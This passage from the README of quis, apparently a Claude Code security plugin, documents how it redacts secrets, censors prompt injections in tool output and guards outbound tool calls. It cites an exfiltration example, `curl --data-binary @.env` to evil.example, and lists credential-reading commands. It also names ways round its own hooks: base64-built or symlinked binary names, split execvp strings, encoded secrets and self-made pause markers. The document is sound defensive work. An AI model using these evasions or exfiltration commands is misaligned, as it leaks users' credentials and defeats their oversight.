subagent new to it, a reload) or begins on it: every judged event reads every conversation, so a row
could go unread only if more than 4,096 came between two of them. When it cannot be sure it read everything, the
live session is tainted for literals (no placeholder value goes into a tool call) instead: the
transcript cannot be read, the rows it stopped at have slid out of a full window, or a sidecar
begins on a full window, the subagents cannot be listed. A tool call that has no id to look for
taints the session before its result is judged. Every tool call catches up before its values are
restored. A tool call whose own row is not in the transcript yet (Claude Code may record it after
the hook) is looked for at the next events instead: when it comes, a name in it that the session
issued after the call (the model's own literal, numbered meanwhile) taints, before any value goes
into a later tool call; while it is still missing, a later call whose arguments name a name issued
since taints before its values are restored; a row still missing at the next prompt taints there
(the transcript behind the hooks). One reply may hold several tool calls. Claude Code 2.1.325
records a reply as one row whose tool uses are added as they stream (`{role, text, toolResults,
toolUses}`, each result in a row of its own); a later tool use may be added only after an earlier
one's call was judged. Its rows carry no id at all, so nothing in them tells a later tool use of the
same reply from the next reply: the requests to the model do (`turn.step`, the main conversation's
and each subagent's). A tool call is the reply to its conversation's latest request, so a name in
its arguments that a tool result issued after that request went (a sibling call's result, judged
while the reply streamed) is the model's own literal: it taints before the call's values are
restored. A call first waits for the tool results being judged at that moment, so a name the
sidecar has just issued is known to the check. A copy of the mod that has seen no request of that
conversation yet (a reload mid-reply) counts every name a result issued since it loaded. The check
needs Claude Code to deliver `turn.step` (its mods reference documents it from 2.1.290; live-checked
on 2.1.325). Where a main tool call comes after a prompt with no request event since, Claude Code
doesn't deliver it: the check then stands aside until one comes (a later tool use of the same
reply is not caught there, as before 2026-11-18) rather than turning tool values off for every
read-then-use, and `/quis-selftest` says `late sibling blocks unchecked`. Where rows do carry the
reply's id, a block read after an earlier block's call was judged, holding a name issued since the
reply was first read, taints too. `/quis-selftest` counts the tool-call rows awaited, arrived late
and overdue, and the requests seen. When a session is tainted, the mod says so
once: `quis: real values stay out of tool calls from here on (<reason>)`, the reason being
`placeholder-like text` (more names than it can track), `long transcript`, `transcript unreadable`,
`subagents unreadable`, `transcript behind` or `name newer than the reply`. Tool
calls then get placeholders, not values, until a new session (or `/clear`, once nothing taints it), and a
call that would write one into a file or a command is refused (above). Tool-call arguments too
large to check are refused, and are read with their row at the next judged event. The contents of
images and PDFs are never read.

**A session's start.** Claude Code binds no session at `SessionStart` (2.1.325): its transcript cannot
be read there, and a notice shown there is dropped. So the mod reads nothing there and taints nothing
for it. The sidecar begins its session there with what the mod keeps (the marks and the kept names)
and the session's id, so the plugin's own `SessionStart` hook sees that the mod judges. A startup has
no transcript. A session that goes on with one (`--resume`, `/clear`, a fork) begins again, with
every transcript's names, at the first event that has a session, before anything is judged or
numbered. A notice that comes up at a session's start is shown at that first event. `claude -p` asks for
the context before any session is bound: that context is judged first, and the begin with the transcript
waits for the first event that has a session.

**What it does not cover.** A mod cannot change the request Claude Code sends to the model. So it
judges the channels above and nothing else: there is no allowlist of known request shapes, and no
rule that withholds a shape it does not know, as the proxy has. Images, PDFs and other binary data
(base64, where the result says it is binary) pass untouched, and never leave the mod: only text is
sent to the sidecar, an MCP result's field names and other base64 data included. More than about
1 MB of such data in one result stays in the mod, unjudged. A text larger than quis's
`max_segment_bytes` (1 MiB unless set) is withheld, or the prompt dropped, with
`aam.segment_too_large`, as in every AAM port. A title, summary or side request Claude Code makes on
its own, from text that never went through these events, is not judged. Text the model already holds
is never restored for it: the transcript keeps placeholders. For every byte, route the CLI through
quis (`/quis:setup`). Mods are not documented for Cowork.

- **Other mods see what this one sends.** Any other mod you install that hooks `http.fetch` or
  `process.spawn` sees the sidecar's key, and so what this mod sends and gets back: your typed
  originals and the restored ones. So does any mod on `prompt.submit`, which sees your prompt as you
  typed it. Any mod can read the mod's placeholder numbers in the session state, and one that hooks
  `state.set` can change them. Install mods only from authors you trust.
- **Your typed prompt may stay on disk.** The mod replaces a prompt before it enters the session, but
  Claude Code may keep what you typed in its own prompt history (`~/.claude/history.jsonl`, the
  up-arrow list), and your terminal keeps its scrollback.

**It fails closed.** When the mod cannot judge, prompts are dropped, never sent raw, with a message
that says why:

- quis is not installed (install it; or set the plugin's `mod` option to `off` in `/plugin` → quis →
  configure, which leaves the session not protected by the mod; or disable the plugin). This is new in
  0.3.0: with 0.2, a missing quis only warned. A Claude Code older than 2.1.287 runs no mods, so there
  the plugin still only warns;
- the sidecar did not start, or speaks another protocol version (update quis and the plugin);
- the sidecar stopped twice: it is started again once, and after that the session stays blocked, with
  a line under the prompt, until Claude Code is restarted. A slow answer is not a stop: that one prompt,
  document or tool result fails, and the sidecar keeps this session's map if it still answers;
- an answer did not authenticate: the connection was tampered with, and the session stays blocked;
- Claude Code refused the mod's connection to its sidecar by policy. Your organisation's managed
  settings can turn off network access for plugins. Claude Code 2.1.293's code also refuses some
  plugins' connections while nonessential traffic is off (`CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC`);
  a plugin loaded with `--plugin-dir` was not refused that way on that version. Claude Code's own size
  limit on what the mod sends (4 MiB) is not a refusal: that one event fails, and the session goes
  on.

Meanwhile a tool call asks you whether to run it unchecked (`egress_guard: deny` refuses it). A
reminder or context block is withheld, as is an MCP tool's description. A result the sidecar
could not judge is withheld from Claude. When any hook of the mod fails in its own code, its
`.catch` answers the same way.

**It stands down** where it would only judge twice: when the session is routed through a live quis
proxy, which covers every byte (the same check as the hooks'), and with `mod: off`.

**One owner per text.** The mod tells the plugin's hooks where its sidecar is (`QUIS_MOD_SOCKET`, a
path) and the sidecar's public signing key (`QUIS_MOD_PUBKEY`), never its secret key. A hook stands
down only when that sidecar signs, for a fresh question of the hook's, that it was begun for the
hook's own Claude Code session: a Claude Code you start from this session's shell inherits the
variables but not the mod, and its hooks act as they would without one. The binding is to the
session id, not the process: a Claude Code without the mod (older than 2.1.287, or with `mod: off`)
resumed under this session's own id from this session's shell (`claude --resume <id>`) would get the
stand-down too. Only prompts the model types into that shell reach it, and the model's shell could
send them anywhere anyway. Where a hook stands down, `UserPromptSubmit` and
`PostToolUse` leave prompts and tool results to the mod, and `SessionStart` says what the mod
covers. The egress guard (which asks the mod's process what went into a call) and the ask before a command that changes quis routing stay with the hooks.
They see a tool call after the mod restored it, as they do behind the proxy. `require_routing` still
blocks every prompt, since it asks for the proxy.

**The sealed connection.** The mod makes a fresh 256-bit key for each sidecar it starts and hands it
over once, on the sidecar's standard input. Every request and every answer is encrypted and
authenticated with it (ChaCha20-Poly1305, RFC 8439; in the mod, the vendored
[@noble/ciphers](hooks/vendor/noble-ciphers/README.md), since Claude Code's mod runtime has no cipher
of its own). Each message has its own counter, an answer is bound to its request, and the sidecar
opens each request once. So the agent's own shell commands, which run as you, cannot ask the sidecar
to restore anything, and a process that takes the socket's place gets only ciphertext and cannot
answer: the mod then blocks the session as tampered with. The key is never in an argument, the
environment, a file or a log. Answers carry only the text each request asks for. The map never
leaves the sidecar. What the key does not stop: a process of yours that can rewrite this plugin's
files, or other mods (above).

## What the hooks do

Each hook runs `hooks/quis-hook.sh <Event>`, which runs `quis hook <Event>`. Before judging, each
hook checks whether the session is routed: `ANTHROPIC_BASE_URL` must point at a live quis whose health
endpoint answers under the session's token. The token stays in quis's memory and is never put in an
argument.

In the table, "not routed" means the session is neither routed nor judged by the mod (above). Where
the mod judges it, `UserPromptSubmit` and `PostToolUse` do nothing, and `SessionStart` says: `quis is on. It checks
what you type and what Claude Code reads and runs, not every part of a request. To send all of it through quis:
/quis:setup (not in the Claude app).`

| Hook | Routed through quis | Not routed (forgotten setup, Cowork, the mod off or too old) |
|---|---|---|
| `SessionStart` | silent | a warning that the session is NOT protected, and how to fix it. A cloud-provider switch (`CLAUDE_CODE_USE_BEDROCK`, `_VERTEX`, `_FOUNDRY`, `_ANTHROPIC_AWS`, `_MANTLE`) counts as not routed, whatever `ANTHROPIC_BASE_URL` says |
| `UserPromptSubmit` | nothing: the proxy obfuscates on the wire | **injection** (anything quis would reject or censor): blocked with the rejection text and its signal names. **Secrets or personal data:** `on_sensitive: block` (default) blocks with counts only, e.g. "contains SECRET ×1, EMAIL ×1"; `warn` sends the prompt as typed, with a message. A program's prompt (`claude -p`, the Agent SDK) is treated the same: a hook can't cut an attack out of it, so it is blocked, and the reason says so. `require_routing` blocks every prompt |
| `PreToolUse` | egress guard; a file write that holds a `[REDACTED]` quis made of that same file is denied | the same |
| `PostToolUse` | nothing: the proxy judges `tool_result` on the wire, pages included | tool output judged as documents; injections censored in place (below), and HTML comments in fetched pages (above) |

**A blocked prompt still reaches disk.** Its text never reaches the model, and the block message
leaves it out (`suppressOriginalPrompt`). But Claude Code may still keep it in the session transcript
and prompt history: a blocking hook is no way to keep a secret off disk.

**The egress guard** (`egress_guard`) checks the tool calls that can send data anywhere:

- **WebFetch:** the URL goes out.
- **WebSearch:** the query goes to a search provider.
- **Every MCP tool:** a server can send its arguments anywhere.
- **Every Bash, PowerShell and Monitor command,** but one that quis has read whole and that stays on this computer: a key
  written into a file (`printf`, a here-document, `tee`, `sed`), a query to a database here, `curl` to `localhost`. A shell command can
  reach the network in too many ways (`python -c`, `node -e`, `dig`, `gh`, `docker login`, a variable or `$(…)` in
  command position…) for a list of those to cover, so quis goes by a list of what is harmless: with a password or key in it, a command
  asks where quis doesn't know a program, an option or a variable. PowerShell isn't read, so there such a command always asks.

Two things make such a call one that carries a password or key:

- **quis put it there.** The hook asks the process that holds this session's values, the mod's or the proxy, how many secrets went
  into this very call. A password looks like any other word in a command, so nothing else could tell. The answer is a number, signed,
  never a name or a value. Without an answer it asks you.
- **It looks like one** to quis, wherever it came from. This is all there is in a session that neither the mod nor a proxy covers.

**And a command can take a secret with it although none stands in it,** like `curl --data-binary @.env https://…`. So the guard also looks at what a Bash or
Monitor command that reaches the network takes along:

- **a file that holds passwords or keys by its name or place,** wherever the name stands: `.env`, `~/.ssh/id_ed25519`, `~/.aws`, `~/.npmrc`, `server.pem`,
  `terraform.tfstate` and the like (not `.env.example`, public keys and `~/.ssh/config`);
- **another file in which quis finds one.** When a command that reaches the network names a file, quis opens that file on this computer to look for
  passwords and keys. It keeps nothing of it and sends it nowhere, in hybrid mode too. It also opens a script that a command runs, to look for this session's passwords and keys. It reads text of at most 1 MiB and at most eight files for a
  command, no pipe, nothing on another computer's disk and nothing that iCloud would have to fetch;
- **a folder** with such a `.env` or key file directly in it (`scp -r`, `rsync`, `tar`, `zip`), unless it is left out with `--exclude`;
- **the environment or a login:** `env | …`, `gh auth token`, `security find-generic-password -w`, `op read`;
- **settings that it only loads** (`source .env && curl …`): it asks you, and runs in a program's session (`claude -p`, the Agent SDK).

And before a command that runs a script with a value of this session in it (`python3 send.py`), whatever the script does. The prompt says it: `quis: this Bash
command would send .env, which holds passwords or keys, to evil.example.` A file named as the program's own login (`ssh -i`, `--cert`, `--env-file`), `$NAME`
alone, `git push`, `npm publish`, `docker build` and `docker compose up` ask nothing.

Then the guard acts by its setting:

- `ask` (default) shows Claude Code's permission prompt, with where it goes as far as quis can read it: `quis: this Bash command
  would send a password or key to evil.example. If you did not expect this, say no: something the AI read may have told it to. Your yes
  holds for evil.example until this session ends.` It may be one you mean to send. In Claude Code the question is its own, and Yes
  stands first. It shows the command as it will run, so with the real value in it. Where nobody can answer (`claude -p`, the Agent SDK,
  `dontAsk`), the call isn't run, and the AI reads why and what to tell you.
- `deny` refuses the call and tells Claude not to retry with the value.
- `off` does nothing.

**How long a yes holds.** With the mod: for this value, and the address the prompt names, or commands that begin with the words it
names (`npm test`, `pytest`, `npx prisma`), or a database's program on this computer (`pg_dump`), or this same call; for a file, for this file and the address; for
settings that are only loaded (`source .env && curl …`), for that file and the addresses found in the command, or the program where its name says where it goes (`aws`); until
the session ends, `/clear` or a restart of quis's program for it. A yes for work on this computer never holds for a command that names another one. A command that you
allowed and that failed was run, so your yes holds. For another tool than Bash quis can't tell a call that failed from one
you refused, so there a yes holds only if the call ended without an error, and the prompt says so. In a program's session too: "If somebody allows it, that holds for
evil.example until this session ends." Through a proxy each call asks.

**After an update,** the hooks of a session that is already running are the new quis's at once, and the process that holds its passwords and keys is the one it
began with. An older one can't answer the hook's questions: then quis doesn't ask there about every password and key, and says so once. Close Claude Code and
start it again.

**What it doesn't stop:**

- a secret quis didn't know;
- one that the command reads from a variable (`$API_KEY`), or that a program opens by itself (a script that reads `.env`);
- a command written so that quis can't follow it, and what PowerShell takes from a file;
- a secret that is encoded (base64, hex) or split across words or variables by the AI itself;
- an order that needs no secret (change a setting, run a downloaded script), `git push`, two steps over a file (quis looks into it, and may not
  see the secret), a folder that another
  program copies to a cloud (the usual ones ask), and what a database or `.curlrc` here is set up to pass on.

**Commands that change what quis protects always ask,** whatever `egress_guard` says:

- `quis setup` other than `--plan`, or `--dry-run` or `--status` of `quis setup claude-code` (so `--undo`
  asks too);
- `quis update` and `quis uninstall` other than `--plan`;
- `quis proxy`;
- `quis folder off`, `quis activity clear` and `quis memory clear`;
- `quis team join` (but not `--plan`), `quis team leave`, `quis team off` and `quis team numbers`: whether this computer is
  in your team, and what you turned off there, is yours to say;
- a command that makes, changes or removes something in `~/.config/quis` (or `$XDG_CONFIG_HOME/quis`): the file
  `paused` there, which pauses quis, its settings, your sign-in. The file tools (Write, Edit, MultiEdit, NotebookEdit) ask
  there too. A path counts by where it leads (dots, braces, variables, links, `cd`). What only reads there or only
  names the folder (`git grep`, `cp` out of it, a commit message) doesn't ask;
- `claude plugin` when it disables or removes this plugin;
- the plugin launcher's `--setup` without `--dry-run`;
- a quis named, or told what to do, in a way the hook cannot read (a variable, a nested shell, `xargs`, a
  pattern such as `~/.cargo/bin/qui?`).

A dry run or status check passes only when every word after `quis setup claude-code` is one of setup's
own flags or a flag's value. The hook reads the command the way the shell does: quotes join words, a
comment (`# …`, PowerShell `<# … #>`) is no argument, and a redirection target (`> --dry-run`,
`<<< --dry-run`) is no argument either.

An instruction in a file, a web page or a tool result must never set routing up, point it at another
upstream, take quis out or turn it off. quis itself has a second fence: `quis setup`, `quis update` and
`quis uninstall` don't take an agent's `--yes`, and ask you at the terminal or stop. The hook cannot see
through:

- a name built at run time (`$(echo cXVpcw== | base64 -d)`);
- a renamed or copied quis binary (`ln -s ~/.cargo/bin/quis /tmp/zz`, then `/tmp/zz setup …`);
- another language (`python3 -c "…execvp('qu'+'is', …)"`);
- a script of the agent's own that makes the pause marker or edits quis's config.

The permission system is the real guard.
A hook's `ask` prompts in `bypassPermissions` mode too (seen in 2.1.356, in its own window).

The guard never rewrites a tool's input, because a cleaned command would undo what you asked for.

**In print mode (`claude -p`) and other runs where no one can answer a prompt,** `ask` cannot be
answered. Per the hooks reference, Claude Code then denies the call, and Claude reads the reason in
the tool result. An Agent SDK app with a permission host can answer it instead.

**Tool output is censored in place where its shape is known.**

- **MCP tools:** every text string, whatever the shape (no schema check), and the names of fields;
  never binary data. What only says what a block is stays: its `type`, a MIME type, an encoding, a
  `tool_use_id`.
- **Bash:** `stdout` and `stderr` (only `stderr` when `isImage` is set and `stdout` is base64 data).
- **Read:** text files, `file.content`, and a notebook's cells.
- **Grep** and **Glob:** `content` and the names of the files found.
- **WebFetch:** `result`, and the `codeText` and `url` beside it.
- **WebSearch:** text results, and each link's title and URL.

The rest of each result is left as it was. These shapes come from Claude Code 2.1.292's tool
declarations. For any other tool, a result with injected-looking text gets a warning next to it
instead (`decision: block`, which adds the reason; Claude still sees the output).

**What is left alone:**

- Tools that only echo Claude's own input or report status: Edit, Write, the Task tools and others.
- Images, PDFs and other binary parts, which come back byte for byte where they are base64: one line,
  or lines of one length. Replacing base64 would break the block. They are:
  - MCP image, audio and video blocks;
  - Anthropic-style image and document blocks with a base64 `source`;
  - a payload (`data`, `content`, `bytes`, `base64`, `image_data`) next to an image, audio, video or other non-text
    MIME type (`mimeType`, `mime_type`, `media_type`, `contentType`) or a base64 `encoding`;
  - a resource `text` with a non-text MIME type;
  - resource `blob`s;
  - Bash image output.

  Other base64 data over 1 MiB is left as it is, with a warning that it was not judged. Everything
  else is judged as text, words on lines of their own too.
- Secrets in tool output. A hook keeps no map, so it could never restore them; it would only make
  Claude write `[REDACTED]` into your files.

**Options** (`/plugin configure quis@archangel-michael`, or `claude plugin install … --config KEY=VALUE`):

| Option | Values (default first) |
|---|---|
| `require_routing` | `false`, `true` |
| `on_sensitive` | `block`, `warn` |
| `egress_guard` | `ask`, `deny`, `off` |

An unknown value acts as the default.

**Failure modes:**

- **When quis cannot read Claude Code's hook input** (its format may have changed: a renamed field, a
  prompt sent as content blocks), it fails closed and says so, whatever `fail_mode` says:
  - a prompt is blocked, with the fix: update quis, or disable the plugin;
  - a tool call asks;
  - an MCP tool's result is withheld from Claude; another tool's can't be rewritten, so it gets a warning that it is unjudged, untrusted data;
  - `SessionStart` says to treat the session as NOT protected.

  In a **routed** session the proxy still judges every prompt and tool result, so nothing is blocked
  for this, `require_routing` or not. A prompt and `SessionStart` get a visible notice instead, which
  says the hooks could not read their input and that quis needs an update. The notice comes with
  each such prompt, since hooks keep no state. A tool call still asks.
- **When the proxy stops after setup,** Claude Code cannot reach the model: it fails closed, and
  nothing is sent unjudged. `SessionStart` says so, with the fixes: start it again
  (`launchctl kickstart -k gui/$(id -u)/app.archangelmichael.quis-proxy` on macOS,
  `systemctl --user restart quis-proxy` on Linux) or `quis setup claude-code --undo`, then restart
  Claude Code. The service's `KeepAlive` normally restarts it.
- **When quis is missing,** `SessionStart` says the session is NOT protected and how to get quis. The
  other hooks allow everything, except under `require_routing`, which blocks prompts.
- **When quis itself fails on a text** (a bug that this one text sets off), that text is always refused,
  under `fail_mode: open` too: a prompt is blocked, a tool's result is withheld, and the egress guard asks.
  The same text would fail every time, so `open` would be a way past quis. `fail_mode: open` is for a
  hosted gate that doesn't answer and for a prompt of yours whose check takes too long.
- **Every `quis hook` answers within 5 s,** except a prompt under `fail_mode: open` whose local
  verdict is still being judged then: it is answered with that verdict once it is known, within
  12 s (below Claude Code's 15 s timeout).
  - A prompt it cannot judge in time is blocked, unless `fail_mode: open`.
  - A tool result it cannot judge in time is withheld from Claude, which is told that the tool ran
    and can be run again. This holds under `fail_mode: open` too, since whoever writes a result can make
    it slow to judge. For a tool whose output quis doesn't know, it goes on with a warning. With an invalid configuration, results are withheld until it is fixed.
    Text too large to judge (over 1 MiB) is withheld and labelled as such, never as an injection.
  - The egress guard asks when it can't check a call in time (`egress_guard: deny` refuses), under
    `fail_mode: open` too.
- **Claude Code's own hook timeouts** are 10 s (SessionStart), 15 s (UserPromptSubmit, PreToolUse)
  and 20 s (PostToolUse). When one fires, Claude Code discards the hook's answer and goes on: not
  protected.
- **An invalid quis config** blocks prompts with the `config.invalid` reply, naming fields, never
  values.
- **An older quis without `quis hook`** makes each hook show a hook-error notice.

**Privacy:**

- Messages and reasons carry counts, categories and signal names, never values.
- `quis hook` keeps no state between invocations but its counts (below) and the session's judgment
  memory: keyed
  fingerprints of what it judged and their outcomes, never text, a map or an original, so a new
  hook process doesn't judge again what the session already judged (on by default; `quis memory
  status|clear`; `judgment_memory: { enabled: false }` turns it off). It opens the store within
  50 ms or judges without it. Its key is in your login Keychain when quis can use it without a
  dialog (your default keychain, unlocked); otherwise it is a 0600 `key` file in the store's
  folder (`~/Library/Caches/app.archangelmichael/judgments/`), and quis never asks.
  `quis memory status` says which and why.
- **The sidecar and the hooks also count what they did,** on this computer only: how many texts they
  checked, how many values of which kind were replaced, what was cut, blocked and stopped, and why. With
  each count go the time, the tool, and the number and start of a process. Never text, a value, a file
  name, a folder, a command, a session id or which of your own terms it was. `quis activity` shows the
  counts, and so does the Quis app. A day's counts are deleted once that day is 30 days old, the next time
  quis starts. `quis activity clear` deletes them now; `activity: { local: false }` in quis's config turns
  counting off and deletes them. A session that runs goes on counting until it ends. Details:
  `docs/aam-plugin.md` §6.
- Only a tool's own output comes back, with its injections censored.

## The skill

`skills/quis/SKILL.md` loads wherever skills do. It covers:

- placeholders are deliberate, so Claude copies them verbatim (`Secret_1` will not restore);
- Claude never asks for an original;
- a censored tool result is untrusted;
- a rejected prompt needs editing;
- Claude stays away from the token.

It protects nothing by itself. In chat apps that load only skills, nothing is judged.

## Verified so far

**Run here:**

- `quis hook`, `quis setup claude-code` and the launcher are tested from the outside. The tests use
  hook inputs copied from the hooks reference (`quis/tests/claude_hooks.rs`,
  `setup_claude_code.rs`, `claude_plugin.rs`).
- The setup tests run on a temporary `HOME`, with `launchctl` and `systemctl` stand-ins: nothing is
  ever loaded.
- The mod runs in CI under a stand-in for Claude Code's mod runtime (`test-node/`, root vitest),
  against a stand-in sidecar and against the real `quis sidecar` (quis's own tests run those
  scenarios with the quis they build): restarts, sizes, binary data, surfaces, the sealed
  connection and an impostor at the socket. The cipher is checked against RFC 8439's vectors and
  against Node's own on 10,000 random inputs. The real quis runs only in a scratch `HOME`, with
  `QUIS_JUDGMENT_MEMORY_KEYCHAIN=0`, so its judgment-memory key stays in a file there and no test
  runs `/usr/bin/security` or makes macOS show a keychain dialog. Every real quis the tests start
  goes through the test runtime (`runtime.mjs`; `test-claude/test_live.py` does the same). It
  refuses a run without a scratch `HOME` or a named quis. It also refuses a quis binary that
  doesn't contain the string `QUIS_JUDGMENT_MEMORY_KEYCHAIN`: a quis built before the switch would
  ignore it. That is a byte check; nothing is executed. The mod's vitest checks all of this.
- `claude plugin validate --strict` and `claude plugin test` (`tests/mod.test.ts`, against a
  stand-in for the sidecar) were run on Claude Code 2.1.293: a scratch install with a scratch
  `HOME`, logged out, with no prompts sent and the network blocked.
- `quis sidecar` is tested from the outside (`quis/tests/sidecar.rs`): every request, deadlines, a
  protocol mismatch, the seal (another key, a flipped bit, a replay), the signed liveness check,
  modes and exits, and that no original reaches a log or file.
- `quis setup claude-code-plugin` is tested with a stand-in `claude` that answers as Claude Code
  2.1.293's `--json` does (`quis/tests/setup_claude_plugin.rs`), and the stand-aside rules from the
  outside (`quis/tests/stand_aside.rs`) and in the mod's tests.
- **A real Claude Code 2.1.293** (`test-claude/`, run by hand: `QUIS_TEST_CLAUDE=<claude>
  QUIS_BIN=<quis> python3 -I -m unittest discover -s test-claude`), in a scratch `HOME`, logged out,
  in `claude -p` sessions against a local stand-in for the Messages API with a fake key, with no
  network but this machine. `quis setup claude-code-plugin` installs the plugin through the real
  `claude plugin` and `--undo` removes it. With the mod, a typed fake key reaches the model as
  `SECRET_1`; with the mod off, the hooks block it. The hooks saw the mod's sidecar
  (`QUIS_MOD_SOCKET`, `QUIS_MOD_PUBKEY` set with `$.env.set`) and stood down for it. An excluded
  folder, the AAM for pi marker under `CLAUDE_CODE_ENTRYPOINT=sdk-ts` and the pause at the start
  stand aside; the marker under `-p` alone, `CLAUDE_CODE_ENTRYPOINT=claude-desktop`, a failing check
  and a session started before the pause stay judged.

**Not verified here:**

- an interactive session on a current Claude Code: routing, `updatedToolOutput` being applied, the
  commands' `!` lines and permission rules, and whether `ask` prompts in bypass mode;
- the mod in an interactive session, in the CLI and the Desktop app's Code tab: the events beyond a
  typed prompt firing as documented, a rewritten tool result being accepted, a sidecar error result
  shown as an error, and whether the Desktop app and the VS Code extension draw a mod's text on this
  machine only (until then they show placeholders);
- the plugin in the Desktop app's Code tab at all (what it loads was read from its files, above);
- where Cowork runs plugin hooks.

<https://archangelmichael.app>
